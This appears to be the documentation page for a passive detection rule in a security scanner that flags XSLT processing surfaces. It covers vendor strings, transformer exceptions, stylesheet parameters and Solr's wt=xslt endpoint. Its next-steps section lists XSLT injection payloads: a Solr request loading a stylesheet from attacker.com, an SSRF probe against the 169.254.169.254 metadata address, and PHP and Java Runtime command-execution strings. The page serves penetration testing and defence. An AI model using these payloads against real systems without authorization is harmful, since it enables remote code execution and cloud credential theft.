# XSLT Processing Surface

**ID:** `hunt-xslt-processing-surface`
**Category:** Injection (Derived)
**Kind:** Passive
**Colour:** `#f97316`

## What it detects

Identifies XSLT processing surfaces across three signal categories: (A) XSLT vendor/processor disclosures in response bodies — Xalan, Saxon, MSXML, Sablotron, Transformiix, libxslt, TransformerException, and reflected `system-property()` values; (B) XSLT-related request parameters — `wt=xslt` (Solr CVE-2013-6397), generic `stylesheet=`, `xsl=`, `xslt=`, `transform=`, `template=` parameters, and `.xsl`/`.xslt` file uploads; (C) Solr XSLT surface detection — `responseHeader`/`QTime` JSON response on Solr paths or port 8983. References `skills/xslt-injection/`.

## Detection criteria

- XSLT vendor strings in response body: `org.apache.xalan`, `Apache Software Foundation (Xalan Java)`, `net.sf.saxon`, `Saxonica`, `MSXML`, `Sablotron`, `Transformiix`, `libxslt`
- Java transformer exceptions: `TransformerException`, `TransformerConfigurationException`, `javax.xml.transform`
- Reflected XSLT metadata: `xsl:vendor`, `xsl:version`, `xsl:vendor-url` in 200 response body
- XSLT error confirmation: `not valid XSLT` in response
- Solr XSLT response writer: `wt=xslt` query parameter
- Generic XSLT parameters: `stylesheet=`, `xsl=`, `xslt=`, `transform=`, `template=` with non-trivial values
- XSL/XSLT file upload: multipart request with `filename="*.xsl"` or `filename="*.xslt"`
- Solr surface: `"responseHeader"` + `"QTime"` in response body combined with `/solr/` path, port 8983, `wt=xslt`, or `tr=` parameter

## Signal output

- **Title:** `DETECT: XSLT Processor Vendor String in Response (<vendor>)`, `DETECT: XSLT Transformer Exception in Response (<class>)`, `DETECT: XSLT system-property() Value Reflected in Response`, `DETECT: XSLT Validation Error in Response`, `DETECT: Solr XSLT Response Writer Parameter (wt=xslt)`, `DETECT: XSLT Parameter in Request (<param>=)`, `DETECT: XSL/XSLT File Upload`, `DETECT: Solr XSLT Attack Surface`
- **Reporter:** `openhunt-detect`
- **Dedup:** `detect:hunt-xslt-processing-surface:<host>:<path>:<signal-slug>`

## False positive rate

**Low** — XSLT vendor class names and transformer exceptions are highly specific. Generic `transform=` / `template=` parameters may fire on non-XSLT endpoints (Medium confidence). Solr detection requires both a Solr-format response and a Solr-indicative context (path, port, or parameter).

## Next steps

- Confirm XSLT injection: send `<xsl:value-of select="system-property('xsl:vendor')"/>` in a parameter that accepts stylesheet content
- For Solr `wt=xslt`: test `GET /solr/<collection>/select?q=*&wt=xslt&tr=http://attacker.com/payload.xsl`
- For vendor-confirmed processors, attempt SSRF via `<xsl:value-of select="document('http://169.254.169.254/')">`
- For PHP/Sablotron: test `<xsl:value-of select="php:function('system','id')"/>`
- For Java/Xalan: test `<xsl:value-of select="runtime:exec(runtime:getRuntime(),'id')" xmlns:runtime="java.lang.Runtime"/>`
- For XSL uploads: upload a stylesheet that makes an out-of-band request to confirm processing

## Community workflow overlap

None — no community workflows cover XSLT processing surface detection.
